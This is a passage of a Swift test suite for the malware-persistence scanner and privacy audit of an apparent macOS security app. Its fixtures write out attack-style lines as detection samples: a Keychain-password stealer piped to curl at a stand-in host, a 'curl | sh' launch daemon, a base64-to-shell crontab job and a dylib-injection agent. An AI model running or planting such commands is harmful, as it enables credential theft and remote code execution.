import ClarifyDomain
import Foundation
import SQLite3
import Testing

@testable import ClarifyData

/// `PersistenceScanner` reads the home, `/Library`, `/Applications`, the crontabs and malware's drop paths, and goes
/// through the running apps, the Trash, Recent Items and Security's signature check, so these tests hand it temporary
/// folders and fakes for all of them: they never read the owner's folders, trash or delete anything of the owner's, or
/// touch Recent Items.
@Suite("PersistenceScanner")
struct PersistenceScannerTests {
    /// What the fakes saw: the Trash's moves, Recent Items' clears and the signature checks. The Trash moves nothing:
    /// it records each move, and throws the error `failures` gives for a path that ends with its key.
    private final class Log: @unchecked Sendable {
        private let lock = NSLock()
        private var moved: [URL] = []
        private var clears: [[RecentItemsList]] = []
        private var checked: [String] = []
        let failures: [String: NSError]

        init(failures: [String: NSError] = [:]) {
            self.failures = failures
        }

        var trashed: [URL] { lock.withLock { moved } }
        var clearedLists: [[RecentItemsList]] { lock.withLock { clears } }
        var checks: [String] { lock.withLock { checked } }

        func trash(_ url: URL) throws {
            if let failure = failures.first(where: { url.path.hasSuffix($0.key) })?.value {
                throw failure
            }
            lock.withLock { moved.append(url) }
        }
        func clear(_ lists: [RecentItemsList]) { lock.withLock { clears.append(lists) } }
        func check(_ path: String) { lock.withLock { checked.append(path) } }
    }

    /// The values a scan reported, in order.
    private final class ProgressLog: @unchecked Sendable {
        private let lock = NSLock()
        private var recorded: [String] = []

        var values: [String] { lock.withLock { recorded } }

        func add(_ value: String) { lock.withLock { recorded.append(value) } }
    }

    /// The home, the library and the applications folder under `folder`, its `crontab` and `cron/tabs`, and `dropPaths`.
    private static func roots(
        in folder: TemporaryFolder, dropPaths: [(path: String, threatName: String)] = []
    ) throws -> PersistenceScanner.Roots {
        for name in ["home", "Library", "Applications"] {
            try FileManager.default.createDirectory(
                at: folder.url.appendingPathComponent(name), withIntermediateDirectories: true)
        }
        return PersistenceScanner.Roots(
            home: folder.url.appendingPathComponent("home"), library: folder.url.appendingPathComponent("Library"),
            applications: folder.url.appendingPathComponent("Applications"),
            cronPaths: [
                folder.url.appendingPathComponent("crontab").path, folder.url.appendingPathComponent("cron/tabs").path,
            ], malwareDropPaths: dropPaths)
    }

    /// A scanner over `roots` with fakes only: `signatures` answers by the end of the checked path, and an unknown
    /// path is unsigned: neither tampered nor valid, with no team; `apps` locates the apps by bundle id, and no other.
    private static func scanner(
        _ roots: PersistenceScanner.Roots, log: Log,
        processes: [(name: String, path: String, bundleID: String?)] = [],
        signatures: [String: (isTampered: Bool, isValid: Bool, teamID: String?)] = [:],
        recentCount: [RecentItemsList: Int] = [:], recentItems: PersistenceScanner.RecentItems? = nil,
        apps: [String: String] = [:]
    ) -> PersistenceScanner {
        PersistenceScanner(
            roots: roots, runningProcesses: { processes }, trash: { try log.trash($0) },
            recentItems: recentItems
                ?? PersistenceScanner.RecentItems(count: { recentCount }, clear: { log.clear($0) }),
            verifySignature: { path in
                log.check(path)
                return signatures.first { path.hasSuffix($0.key) }?.value ?? (false, false, nil)
            },
            locateApp: { apps[$0] })
    }

    /// `path` inside `folder`, whether reached through `/var` or `/private/var`; the whole path when elsewhere.
    private static func relative(_ path: String?, in folder: TemporaryFolder) -> String {
        guard let path else { return "-" }
        let bases = [folder.url.path, "/private" + folder.url.path]
        let base = bases.first { path.hasPrefix($0 + "/") }
        return base.map { String(path.dropFirst($0.count + 1)) } ?? path
    }

    private static func describe(_ item: PersistenceItem, in folder: TemporaryFolder) -> String {
        [
            item.name, "\(item.location)", relative(item.executablePath, in: folder), String(item.isSuspicious),
            item.reason.replacingOccurrences(of: folder.url.path + "/", with: ""),
        ].joined(separator: "|")
    }

    private static func plist(_ folder: TemporaryFolder, _ path: String, _ values: [String: Any]) throws {
        let url = try folder.file(path, bytes: 0)
        try PropertyListSerialization.data(fromPropertyList: values, format: .xml, options: 0).write(to: url)
    }

    private static func text(_ folder: TemporaryFolder, _ path: String, _ text: String) throws {
        try Data(text.utf8).write(to: try folder.file(path, bytes: 0))
    }

    private static let stealer = "security find-generic-password -s x | curl -F data=@- https://x.invalid\n"

    // MARK: - The persistence scan

    /// A fixture for each layer: running processes, a drop path, launch agents and daemons (injected libraries, a
    /// temporary program, signed, tampered and shell programs), the crontab, Chrome extensions and Downloads.
    private static func persistenceFixture(_ folder: TemporaryFolder) throws -> (
        roots: PersistenceScanner.Roots, processes: [(name: String, path: String, bundleID: String?)]
    ) {
        let good = try folder.file("bin/good", bytes: 100).path
        let bad = try folder.file("bin/bad", bytes: 100).path
        let tool = try folder.file("bin/tool", bytes: 100).path
        let shell = try folder.file("bin/sh", bytes: 100).path
        let amos = try folder.file("drops/.amos", bytes: 10).path
        let roots = try Self.roots(
            in: folder,
            dropPaths: [
                (amos, "Trojan.MacOS.AMOS.Stealer"),
                (folder.url.appendingPathComponent("drops/none").path, "Trojan.MacOS.None"),
            ])
        try Self.plist(
            folder, "home/Library/LaunchAgents/com.evil.dyld.plist",
            ["ProgramArguments": [tool], "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"]])
        try folder.file("home/Library/LaunchAgents/readme.txt", bytes: 10)
        try FileManager.default.createSymbolicLink(
            at: folder.url.appendingPathComponent("home/Library/LaunchAgents/com.link.plist"),
            withDestinationURL: folder.url.appendingPathComponent("home/Library/LaunchAgents/com.evil.dyld.plist"))
        try Self.plist(folder, "Library/LaunchAgents/com.tmp.agent.plist", ["Program": "/private/tmp/evil"])
        try Self.plist(folder, "Library/LaunchDaemons/com.good.daemon.plist", ["Program": good])
        try Self.plist(folder, "Library/LaunchDaemons/com.bad.daemon.plist", ["Program": bad])
        try Self.plist(
            folder, "Library/LaunchDaemons/com.shell.daemon.plist",
            ["ProgramArguments": [shell, "-c", "curl http://x.invalid | sh"]])
        try Self.text(folder, "crontab", "* * * * * echo aGk= | base64 -d | sh\n")
        try FileManager.default.createDirectory(
            at: folder.url.appendingPathComponent("cron/tabs"), withIntermediateDirectories: true)
        let extensions = "home/Library/Application Support/Google/Chrome/Default/Extensions"
        try Self.text(
            folder, "\(extensions)/abcdef/1.0/manifest.json",
            #"{"name":"Evil","permissions":["cookies","webRequestBlocking","<all_urls>"]}"#)
        try Self.text(
            folder, "\(extensions)/ghijkl/2.0/manifest.json",
            #"{"name":"Listed","permissions":["cookies","webRequestBlocking","<all_urls>"],"update_url":"https://x.invalid"}"#
        )
        try Self.text(folder, "home/Downloads/x.sh", Self.stealer)
        try Self.text(folder, "home/Downloads/y.sh", "echo hello\n")
        return (
            roots,
            [
                ("Evil", "/private/tmp/evilproc", nil), ("Good", good, "com.good"),
                ("System", "/System/Library/x", nil),
                ("Bad", bad, nil),
            ]
        )
    }

    private static let fixtureSignatures: [String: (isTampered: Bool, isValid: Bool, teamID: String?)] = [
        "bin/good": (false, true, "TEAMGOOD"), "bin/bad": (true, false, nil), "bin/tool": (false, true, "TEAMTOOL"),
        "bin/sh": (false, true, "TEAMSH"),
    ]

    /// Each layer's finds, in the layers' order, and the progress the scan reports. A launch item suspicious for its
    /// injected libraries or its shell payload keeps that reason when its program is signed by a team, and only a clean
    /// one reads as verified (spec 020, R5).
    @Test func aScanFindsWhatEachLayerAllows() async throws {
        let folder = try TemporaryFolder()
        let fixture = try Self.persistenceFixture(folder)
        let progress = ProgressLog()

        let items = await Self.scanner(
            fixture.roots, log: Log(), processes: fixture.processes, signatures: Self.fixtureSignatures
        ).scanAllPersistenceItems { progress.add(String($0)) }

        #expect(
            items.map { Self.describe($0, in: folder) } == [
                "Evil|loginItem|/private/tmp/evilproc|true|"
                    + "Active process running from temporary or hidden path (/private/tmp/evilproc)",
                "Bad|loginItem|bin/bad|true|Running process has tampered digital signature (bin/bad)",
                "Trojan.MacOS.AMOS.Stealer|systemLaunchDaemon|drops/.amos|true|"
                    + "Known macOS malware drop path (Trojan.MacOS.AMOS.Stealer)",
                "com.evil.dyld|userLaunchAgent|bin/tool|true|"
                    + "Suspicious DYLD_INSERT_LIBRARIES dylib injection (/tmp/x.dylib)",
                "com.tmp.agent|systemLaunchAgent|/private/tmp/evil|true|"
                    + "Executes from temporary or hidden directory (/private/tmp/evil)",
                "com.shell.daemon|systemLaunchDaemon|bin/sh|true|Suspicious inline shell payload in persistence arguments",
                "com.good.daemon|systemLaunchDaemon|bin/good|false|Verified Apple Developer signature (Team: TEAMGOOD)",
                "com.bad.daemon|systemLaunchDaemon|bin/bad|true|Broken or tampered digital signature (bin/bad)",
                "Cronjob: crontab|systemLaunchDaemon|crontab|true|Suspicious scheduled command in system crontab",
                "Chrome Extension: Evil|userLaunchAgent|"
                    + "home/Library/Application Support/Google/Chrome/Default/Extensions/abcdef/1.0/manifest.json|true|"
                    + "Unlisted browser extension intercepting cookies and all URLs (abcdef)",
                "x.sh|loginItem|home/Downloads/x.sh|true|Script that looks like a Keychain password stealer",
            ])
        // The link in the users' launch agents is skipped before it reports; each folder reports again at its end.
        #expect(
            progress.values == [
                "0.1", "0.4266666666666667", "0.4266666666666667", "0.5733333333333334", "0.5733333333333334",
                "0.6222222222222222", "0.6711111111111111", "0.72", "0.72", "0.82", "0.9", "1.0",
            ])
    }

    /// A launch item's reason says only what Clarify's check found. It is "Launch item" when the plist does not parse,
    /// names no program or one not on disk, or when the program's signature is not broken but did not pass the check,
    /// with a team or without; it calls the item signed, or its team's signature verified, only when the check passed
    /// (ADR-CLARIFY-2026-10-29-004, spec 30-008, R1.a-c).
    @Test func aLaunchItemIsCalledSignedOnlyWhenItsCheckPassed() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let daemons = "Library/LaunchDaemons"
        try Self.text(folder, "\(daemons)/com.garbled.plist", "not a property list")
        try Self.plist(folder, "\(daemons)/com.noprogram.plist", ["Label": "com.noprogram"])
        try Self.plist(
            folder, "\(daemons)/com.missing.plist", ["Program": folder.url.appendingPathComponent("bin/missing").path])
        for name in ["unsigned", "failed", "adhoc", "team"] {
            let program = try folder.file("bin/\(name)", bytes: 100).path
            try Self.plist(folder, "\(daemons)/com.\(name).plist", ["Program": program])
        }
        let signatures: [String: (isTampered: Bool, isValid: Bool, teamID: String?)] = [
            "bin/unsigned": (false, false, nil), "bin/failed": (false, false, "TEAMFAILED"),
            "bin/adhoc": (false, true, nil), "bin/team": (false, true, "TEAMOK"),
        ]

        let items = await Self.scanner(roots, log: Log(), signatures: signatures).scanAllPersistenceItems { _ in }

        #expect(
            items.map { Self.describe($0, in: folder) }.sorted() == [
                "com.adhoc|systemLaunchDaemon|bin/adhoc|false|Signed launch item",
                "com.failed|systemLaunchDaemon|bin/failed|false|Launch item",
                "com.garbled|systemLaunchDaemon|Library/LaunchDaemons/com.garbled.plist|false|Launch item",
                "com.missing|systemLaunchDaemon|bin/missing|false|Launch item",
                "com.noprogram|systemLaunchDaemon|Library/LaunchDaemons/com.noprogram.plist|false|Launch item",
                "com.team|systemLaunchDaemon|bin/team|false|Verified Apple Developer signature (Team: TEAMOK)",
                "com.unsigned|systemLaunchDaemon|bin/unsigned|false|Launch item",
            ])
    }

    /// This Mac's check tells a signature that passes it from a file with none: a copy of `/usr/bin/true`, which Apple
    /// signed with no team, and a script, both in a temporary folder (spec 30-008, R1.e).
    @Test func theLiveCheckTellsAValidSignatureFromNone() throws {
        let folder = try TemporaryFolder()
        let signed = folder.url.appendingPathComponent("true")
        try FileManager.default.copyItem(at: URL(fileURLWithPath: "/usr/bin/true"), to: signed)
        let script = try folder.file("script.sh", bytes: 0)
        try Data("#!/bin/sh\necho hi\n".utf8).write(to: script)

        let valid = CodeSignatureVerifier.verifyBinarySignature(at: signed.path)
        let unsigned = CodeSignatureVerifier.verifyBinarySignature(at: script.path)

        #expect(valid.isValid)
        #expect(!valid.isTampered)
        #expect(!unsigned.isValid)
        #expect(!unsigned.isTampered)
        #expect(unsigned.teamID == nil)
    }

    /// A binary that several layers name is checked once a scan.
    @Test func aScanChecksEachBinaryOnce() async throws {
        let folder = try TemporaryFolder()
        let fixture = try Self.persistenceFixture(folder)
        let log = Log()

        _ = await Self.scanner(
            fixture.roots, log: log, processes: fixture.processes, signatures: Self.fixtureSignatures
        ).scanAllPersistenceItems { _ in }

        #expect(log.checks.filter { $0.hasSuffix("bin/good") }.count == 1)
        #expect(log.checks.filter { $0.hasSuffix("bin/bad") }.count == 1)
    }

    // MARK: - The deep scan

    /// The deep scan checks the apps' signatures, then walks the nine folders, reporting every 1,400 files and at each
    /// folder's end, with the last script it read as the label, cut to its last 34 characters, and the folder's name
    /// before it read one: no hash of any file (spec 020, R1.a, R4.b). It counts files alone, so the app's three
    /// folders are not among them (spec 30-015, R5).
    @Test func aDeepScanWalksTheNineFolders() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        for index in 0..<3_000 {
            try folder.file(String(format: "Library/LaunchAgents/f%04d.txt", index), bytes: 0)
        }
        try Self.plist(
            folder, "home/Applications/T.app/Contents/Info.plist",
            ["CFBundleExecutable": "T", "CFBundleIdentifier": "com.test.t"])
        try folder.file("home/Applications/T.app/Contents/MacOS/T", bytes: 100)
        try Self.text(folder, "home/Downloads/x.sh", Self.stealer)
        for index in 0..<9 {
            try folder.file("home/Downloads/n\(index).txt", bytes: 10)
        }
        let reports = ProgressLog()
        let script = folder.url.appendingPathComponent("home/Downloads/x.sh").path

        let result = await Self.scanner(roots, log: Log(), signatures: ["MacOS/T": (true, false, nil)])
            .scanDeepMalwareFiles { label, count in reports.add("\(label)|\(count)") }

        #expect(result.scannedFilesCount == 3_012)
        #expect(
            result.threats.map { Self.describe($0, in: folder) } == [
                "T.app|loginItem|home/Applications/T.app/Contents/MacOS/T|true|"
                    + "Corrupted or tampered application binary signature",
                "x.sh|loginItem|home/Downloads/x.sh|true|Script that looks like a Keychain password stealer",
            ])
        #expect(
            reports.values == [
                "LaunchAgents|1400", "LaunchAgents|2800", "LaunchAgents|3000", "Applications|3002",
                "...\(script.suffix(34))|3012",
            ])
    }

    /// "files scanned" counts the files the deep scan walks past, and none of the folders it walks into (spec 30-015,
    /// R5.a).
    @Test func theDeepScanCountsFilesNotFolders() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        for name in ["a.txt", "b.txt", "c.txt", "one/d.txt"] {
            try folder.file("home/Downloads/\(name)", bytes: 10)
        }
        try FileManager.default.createDirectory(
            at: folder.url.appendingPathComponent("home/Downloads/two"), withIntermediateDirectories: true)

        let result = await Self.scanner(roots, log: Log()).scanDeepMalwareFiles { _, _ in }

        #expect(result.scannedFilesCount == 4)
    }

    // MARK: - The audit

    /// A SQLite database at `path` inside `folder` whose `table` holds one row for each of `rows`, in `column`.
    private static func database(
        _ folder: TemporaryFolder, _ path: String, table: String, column: String = "value", rows: [String]
    ) throws {
        let url = try folder.file(path, bytes: 0)
        try FileManager.default.removeItem(at: url)
        var db: OpaquePointer?
        defer { sqlite3_close(db) }
        #expect(sqlite3_open(url.path, &db) == SQLITE_OK)
        let inserts = rows.map { "INSERT INTO \(table) VALUES ('\($0)');" }.joined()
        #expect(sqlite3_exec(db, "CREATE TABLE \(table) (\(column) TEXT);" + inserts, nil, nil, nil) == SQLITE_OK)
    }

    /// The audit's numbers are those Clarify counted: Chrome's cookies, every one of them, its history and autofill
    /// from their databases, Recent Items as CoreServices counts them, an empty list as 0 and an unreadable one left
    /// out, Safari's visits, and the Wi-Fi networks the preferences list (spec 021, R1.b, R1.c, R1.e).
    @Test func theAuditCountsWhatItReads() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let chrome = "home/Library/Application Support/Google/Chrome/Default"
        try Self.database(
            folder, "\(chrome)/Network/Cookies", table: "cookies", column: "host_key",
            rows: ["a.test", "b.test", "c.test"])
        try Self.database(folder, "\(chrome)/Web Data", table: "autofill", rows: ["x"])
        try Self.database(folder, "home/Library/Safari/History.db", table: "history_visits", rows: ["1", "2"])
        try Self.plist(
            folder, "Library/Preferences/SystemConfiguration/com.apple.airport.preferences.plist",
            [
                "KnownNetworks": [
                    "a": ["SecurityType": "Open"], "b": ["SecurityType": "WPA2 Personal"], "c": [String: String](),
                ]
            ])

        let audit = await Self.scanner(roots, log: Log(), recentCount: [.applications: 3, .documents: 0])
            .scanProtectionAuditSnapshot()

        let counts: [Int?] = [
            audit.chromeCookiesCount, audit.chromeHistoryCount, audit.chromeAutofillCount, audit.recentAppsCount,
            audit.recentDocsCount, audit.recentServersCount, audit.safariHistoryCount, audit.openWifiCount,
            audit.secureWifiCount,
        ]
        #expect(counts == [3, nil, 1, 3, 0, nil, 2, 1, 2])
    }

    /// A database in WAL mode keeps its newest rows in its "-wal" file until a checkpoint, as Safari's history does
    /// while Safari runs: the audit counts them too (spec 021, R1.e).
    @Test func theAuditCountsRowsStillInTheWriteAheadLog() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let history = try folder.file("home/Library/Safari/History.db", bytes: 0)
        try FileManager.default.removeItem(at: history)
        // The writer stays open, with no checkpoint, so the table and its rows are in History.db-wal alone.
        var db: OpaquePointer?
        defer { sqlite3_close(db) }
        #expect(sqlite3_open(history.path, &db) == SQLITE_OK)
        let inserts = (1...4).map { "INSERT INTO history_visits VALUES ('\($0)');" }.joined()
        let statements =
            "PRAGMA journal_mode=WAL; PRAGMA wal_autocheckpoint=0; CREATE TABLE history_visits (value TEXT);" + inserts
        #expect(sqlite3_exec(db, statements, nil, nil, nil) == SQLITE_OK)

        let audit = await Self.scanner(roots, log: Log()).scanProtectionAuditSnapshot()

        #expect(audit.safariHistoryCount == 4)
    }

    /// What Clarify cannot read it leaves out: a Cookies file that is no database, and preferences that list no network
    /// (spec 021, R1.a, R1.d).
    @Test func theAuditLeavesOutWhatItCannotRead() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        try folder.file("home/Library/Application Support/Google/Chrome/Default/Cookies", bytes: 100)
        try Self.plist(
            folder, "Library/Preferences/SystemConfiguration/com.apple.airport.preferences.plist", ["Version": 1])

        let audit = await Self.scanner(roots, log: Log()).scanProtectionAuditSnapshot()

        let counts: [Int?] = [audit.chromeCookiesCount, audit.openWifiCount, audit.secureWifiCount]
        #expect(counts == [nil, nil, nil])
    }

    /// Every app that says why it would use the camera or the microphone can ask for it, whatever its name, sorted by
    /// name; an app that only scripts other apps is in neither list (spec 021, R2.a).
    @Test func everyAppThatCanAskIsListed() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        for name in ["Zoom", "Slack", "Teams", "Code", "Claude", "Zalo", "Termius", "Other"] {
            try Self.plist(folder, "Applications/\(name).app/Contents/Info.plist", ["NSCameraUsageDescription": "x"])
        }
        try Self.plist(folder, "Applications/Mic.app/Contents/Info.plist", ["NSMicrophoneUsageDescription": "x"])
        try Self.plist(folder, "Applications/Events.app/Contents/Info.plist", ["NSAppleEventsUsageDescription": "x"])

        let audit = await Self.scanner(roots, log: Log()).scanProtectionAuditSnapshot()

        let apps = { (paths: [String]) in
            paths.map { URL(fileURLWithPath: $0).deletingPathExtension().lastPathComponent }
        }
        #expect(apps(audit.cameraAppPaths) == ["Claude", "Code", "Other", "Slack", "Teams", "Termius", "Zalo", "Zoom"])
        #expect(apps(audit.microphoneAppPaths) == ["Mic"])
    }

    /// A privacy database at the user's TCC path inside `folder`, its `access` table holding `rows`: the service, the
    /// client, whether the client is a bundle id (0) or a path (1), and macOS's answer (2 allows).
    private static func privacyDatabase(
        _ folder: TemporaryFolder, rows: [(service: String, client: String, clientType: Int, authValue: Int)]
    ) throws {
        let url = try folder.file("home/Library/Application Support/com.apple.TCC/TCC.db", bytes: 0)
        try FileManager.default.removeItem(at: url)
        var db: OpaquePointer?
        defer { sqlite3_close(db) }
        #expect(sqlite3_open(url.path, &db) == SQLITE_OK)
        let inserts = rows.map {
            "INSERT INTO access VALUES ('\($0.service)', '\($0.client)', \($0.clientType), \($0.authValue));"
        }.joined()
        let schema = "CREATE TABLE access (service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER);"
        #expect(sqlite3_exec(db, schema + inserts, nil, nil, nil) == SQLITE_OK)
    }

    /// The apps macOS allows to use the camera or the microphone are those its privacy database allows, each found by
    /// its bundle id, or by its path while that file is there, sorted by name; an app refused, one this Mac no longer
    /// has, a path that is gone and another service are in neither list (spec 30-015, R4.a, R4.c).
    @Test func theAuditListsTheAppsMacOSAllowsTheCameraOrMicrophone() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let zoom = folder.url.appendingPathComponent("Applications/zoom.us.app").path
        let slack = folder.url.appendingPathComponent("Applications/Slack.app").path
        let tool = try folder.file("bin/ffmpeg", bytes: 10).path
        let gone = folder.url.appendingPathComponent("bin/gone").path
        try Self.privacyDatabase(
            folder,
            rows: [
                ("kTCCServiceCamera", "us.zoom.xos", 0, 2), ("kTCCServiceMicrophone", "us.zoom.xos", 0, 2),
                ("kTCCServiceMicrophone", "com.tinyspeck.slackmacgap", 0, 0),
                ("kTCCServiceMicrophone", tool, 1, 2), ("kTCCServiceMicrophone", gone, 1, 2),
                ("kTCCServiceCamera", "com.removed.app", 0, 2), ("kTCCServiceScreenCapture", "us.zoom.xos", 0, 2),
            ])

        let audit = await Self.scanner(
            roots, log: Log(), apps: ["us.zoom.xos": zoom, "com.tinyspeck.slackmacgap": slack]
        ).scanProtectionAuditSnapshot()

        #expect(audit.cameraAllowedAppPaths == [zoom])
        #expect(audit.microphoneAllowedAppPaths == [tool, zoom])
    }

    // MARK: - Chrome's cookies and downloads history

    /// Chrome's profile under `folder`'s home: a cookies database with 3 cookies and its journal, and a history database
    /// with 2 downloads, their 2 URL chains, 2 pages and 2 visits.
    private static func chromeProfile(_ folder: TemporaryFolder) throws -> (cookies: URL, history: URL) {
        let profile = "home/Library/Application Support/Google/Chrome/Default"
        try Self.database(
            folder, "\(profile)/Network/Cookies", table: "cookies", column: "host_key", rows: ["a", "b", "c"])
        try folder.file("\(profile)/Network/Cookies-journal", bytes: 8)
        let history = try folder.file("\(profile)/History", bytes: 0)
        try FileManager.default.removeItem(at: history)
        var db: OpaquePointer?
        defer { sqlite3_close(db) }
        #expect(sqlite3_open(history.path, &db) == SQLITE_OK)
        let statements = """
            CREATE TABLE downloads (id INTEGER PRIMARY KEY, target_path TEXT);
            CREATE TABLE downloads_url_chains (id INTEGER, chain_index INTEGER, url TEXT);
            CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT);
            CREATE TABLE visits (id INTEGER PRIMARY KEY, url INTEGER);
            INSERT INTO downloads VALUES (1, '/Users/x/Downloads/a.zip'), (2, '/Users/x/Downloads/b.dmg');
            INSERT INTO downloads_url_chains VALUES (1, 0, 'https://a.test/a.zip'), (2, 0, 'https://b.test/b.dmg');
            INSERT INTO urls VALUES (1, 'https://a.test'), (2, 'https://b.test');
            INSERT INTO visits VALUES (1, 1), (2, 2);
            """
        #expect(sqlite3_exec(db, statements, nil, nil, nil) == SQLITE_OK)
        return (folder.url.appendingPathComponent("\(profile)/Network/Cookies"), history)
    }

    /// How many rows `table` holds in the SQLite database at `url`; nil when it cannot be read.
    private static func rows(_ url: URL, _ table: String) -> Int? {
        var db: OpaquePointer?
        defer { sqlite3_close(db) }
        guard sqlite3_open_v2(url.path, &db, SQLITE_OPEN_READONLY, nil) == SQLITE_OK else { return nil }
        var stmt: OpaquePointer?
        defer { sqlite3_finalize(stmt) }
        guard sqlite3_prepare_v2(db, "SELECT COUNT(*) FROM \(table)", -1, &stmt, nil) == SQLITE_OK,
            sqlite3_step(stmt) == SQLITE_ROW
        else { return nil }
        return Int(sqlite3_column_int64(stmt, 0))
    }

    /// A scanner over `roots` whose Trash moves each item into `bin` and records it, as the Trash would, and whose
    /// running apps are `processes`.
    private static func chromeScanner(
        _ roots: PersistenceScanner.Roots, log: Log, bin: URL,
        processes: [(name: String, path: String, bundleID: String?)] = []
    ) throws -> PersistenceScanner {
        try FileManager.default.createDirectory(at: bin, withIntermediateDirectories: true)
        return PersistenceScanner(
            roots: roots, runningProcesses: { processes },
            trash: { url in
                try log.trash(url)
                try FileManager.default.moveItem(at: url, to: bin.appendingPathComponent(url.lastPathComponent))
            },
            recentItems: PersistenceScanner.RecentItems(count: { [:] }, clear: { _ in }),
            verifySignature: { _ in (false, false, nil) }, locateApp: { _ in nil })
    }

    private static let chromeRunning = [
        (
            name: "Google Chrome", path: "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
            bundleID: String?("com.google.Chrome")
        )
    ]

    /// The audit counts the downloads Chrome's Downloads list holds (spec 30-015, R3).
    @Test func theAuditCountsChromesDownloads() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        _ = try Self.chromeProfile(folder)

        let audit = await Self.scanner(roots, log: Log()).scanProtectionAuditSnapshot()

        #expect(audit.chromeDownloadsCount == 2)
        #expect(audit.chromeCookiesCount == 3)
    }

    /// Removing Chrome's cookies moves its cookies database and the journal beside it to the Trash, and says it held
    /// 3 cookies (spec 30-015, R3.b).
    @Test func removingCookiesMovesTheCookiesDatabaseToTheTrash() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        _ = try Self.chromeProfile(folder)
        let log = Log()
        let scanner = try Self.chromeScanner(roots, log: log, bin: folder.url.appendingPathComponent("Trash"))

        let removed = await scanner.removeChromeTraces([.cookies])

        let network = "home/Library/Application Support/Google/Chrome/Default/Network"
        #expect(removed == [.cookies: 3])
        #expect(
            log.trashed.map { Self.relative($0.path, in: folder) } == [
                "\(network)/Cookies", "\(network)/Cookies-journal",
            ])
    }

    /// Removing Chrome's downloads history puts a copy of its history database in the Trash first, then takes the
    /// downloads and their URL chains out of the database, its pages and visits staying (spec 30-015, R3.c).
    @Test func removingDownloadsKeepsACopyInTheTrashAndTheBrowsingHistory() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let history = try Self.chromeProfile(folder).history
        let bin = folder.url.appendingPathComponent("Trash")
        let scanner = try Self.chromeScanner(roots, log: Log(), bin: bin)

        let removed = await scanner.removeChromeTraces([.downloadsHistory])

        let copy = bin.appendingPathComponent("Google Chrome History (before Clarify cleared downloads)/History")
        let counts = ["downloads", "downloads_url_chains", "urls", "visits"].map { Self.rows(history, $0) }
        #expect(removed == [.downloadsHistory: 2])
        #expect(Self.rows(copy, "downloads") == 2)
        #expect(counts == [0, 0, 2, 2])
    }

    /// While Chrome runs, nothing of Chrome's is moved or changed: its cookies stay and its downloads stay listed (spec
    /// 30-015, R3.d).
    @Test func nothingOfChromesIsRemovedWhileChromeRuns() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let chrome = try Self.chromeProfile(folder)
        let log = Log()
        let scanner = try Self.chromeScanner(
            roots, log: log, bin: folder.url.appendingPathComponent("Trash"), processes: Self.chromeRunning)

        let removed = await scanner.removeChromeTraces([.cookies, .downloadsHistory])

        #expect(removed.isEmpty)
        #expect(log.trashed.isEmpty)
        #expect(Self.rows(chrome.cookies, "cookies") == 3)
        #expect(Self.rows(chrome.history, "downloads") == 2)
    }

    /// When the Trash refuses the history's copy, the downloads stay: nothing is deleted without its copy in the Trash
    /// (spec 30-015, R3.e).
    @Test func theDownloadsStayWhenTheCopyCannotGoToTheTrash() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let history = try Self.chromeProfile(folder).history
        let log = Log(failures: [
            "(before Clarify cleared downloads)": NSError(
                domain: NSCocoaErrorDomain, code: NSFileWriteNoPermissionError)
        ])
        let scanner = try Self.chromeScanner(roots, log: log, bin: folder.url.appendingPathComponent("Trash"))

        let removed = await scanner.removeChromeTraces([.downloadsHistory])

        #expect(removed.isEmpty)
        #expect(Self.rows(history, "downloads") == 2)
    }

    /// Without a privacy database it can read, as without Full Disk Access, the audit knows no allowed app, and the apps
    /// that can ask are still listed (spec 30-015, R4.b).
    @Test func withoutThePrivacyDatabaseTheAuditKnowsNoAllowedApp() async throws {
        let missing = try TemporaryFolder()
        let unreadable = try TemporaryFolder()
        try unreadable.file("home/Library/Application Support/com.apple.TCC/TCC.db", bytes: 100)
        try Self.plist(missing, "Applications/Zoom.app/Contents/Info.plist", ["NSCameraUsageDescription": "x"])

        let none = await Self.scanner(try Self.roots(in: missing), log: Log()).scanProtectionAuditSnapshot()
        let broken = await Self.scanner(try Self.roots(in: unreadable), log: Log()).scanProtectionAuditSnapshot()

        #expect(none.cameraAllowedAppPaths == nil)
        #expect(none.microphoneAllowedAppPaths == nil)
        #expect(none.cameraAppPaths.map { URL(fileURLWithPath: $0).lastPathComponent } == ["Zoom.app"])
        #expect(broken.cameraAllowedAppPaths == nil)
        #expect(broken.microphoneAllowedAppPaths == nil)
    }

    /// The Privacy screen's traces are the audit's counts that Clarify read, one item each, under the names the
    /// Protection manager gives them (spec 021, R8.a).
    @Test func thePrivacyTracesAreTheAuditsCounts() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        try Self.database(
            folder, "home/Library/Safari/History.db", table: "history_visits", rows: (1...8).map(String.init))
        try Self.database(
            folder, "home/Library/Application Support/Google/Chrome/Default/Network/Cookies", table: "cookies",
            rows: ["a", "b", "c"])
        let reader = PrivacyAuditReader(
            roots: roots, recentItems: PersistenceScanner.RecentItems(count: { [:] }, clear: { _ in }),
            locateApp: { _ in nil })

        let result = await PrivacyTraceScanner(reader: reader).scanPrivacyTraces()

        #expect(
            result.items.map { "\($0.source.rawValue)|\($0.name)|\($0.itemCount)" } == [
                "Safari|Browsing History|8", "Google Chrome|Cookies|3",
            ])
    }

    // MARK: - Cleaning

    /// Recent Items lists holding `counts`, a list left out unreadable; a clear empties the lists it is given, but those
    /// in `stuck`, and records what it was asked.
    private final class RecentLists: @unchecked Sendable {
        private let lock = NSLock()
